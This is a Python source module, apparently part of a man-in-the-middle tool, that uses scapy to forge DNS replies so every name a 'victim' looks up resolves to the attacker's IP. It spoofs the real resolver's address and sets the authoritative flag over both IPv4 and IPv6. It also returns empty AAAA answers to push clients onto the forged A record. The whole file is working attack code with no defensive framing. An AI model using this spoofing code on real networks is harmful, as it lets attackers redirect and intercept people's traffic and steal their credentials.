"""Forged DNS answers: every name the victim asks about -> our IP."""

from scapy.all import DNS, DNSRR, Ether, IP, IPv6, UDP, sendp

from config import DNS_TTL
from state import state


def answer_dns4(q):
    """Answer an IPv4-transport DNS query from the victim with OUR IP."""
    dns_q = q[DNS]
    try:
        resp = (Ether(dst=state.target_mac) /
                IP(src=q[IP].dst, dst=q[IP].src) /
                UDP(sport=q[UDP].dport, dport=q[UDP].sport) /
                DNS(id=dns_q.id, qr=1, aa=1, qd=dns_q.qd))
        if dns_q.qd.qtype == 1:               # A record -> our IP
            resp = resp / DNSRR(rrname=dns_q.qd.qname, ttl=DNS_TTL,
                                rdata=state.my_ip)
        # AAAA / HTTPS / others: empty answer -> client falls back to A
        sendp(resp, verbose=0)
        name = dns_q.qd.qname.decode(errors="replace").rstrip(".")
        print(f"[->] DNS '{name}' -> {state.my_ip}")
    except Exception as e:
        print(f"[!] DNS answer failed: {e}")


def answer_dns6(q):
    """Answer an IPv6-transport DNS query from the victim with OUR IP."""
    dns_q = q[DNS]
    try:
        resp = (Ether(dst=state.target_mac) /
                IPv6(src=q[IPv6].dst, dst=q[IPv6].src) /
                UDP(sport=q[UDP].dport, dport=q[UDP].sport) /
                DNS(id=dns_q.id, qr=1, aa=1, qd=dns_q.qd))
        if dns_q.qd.qtype == 1:
            resp = resp / DNSRR(rrname=dns_q.qd.qname, ttl=DNS_TTL,
                                rdata=state.my_ip)
        sendp(resp, verbose=0)
    except Exception:
        pass
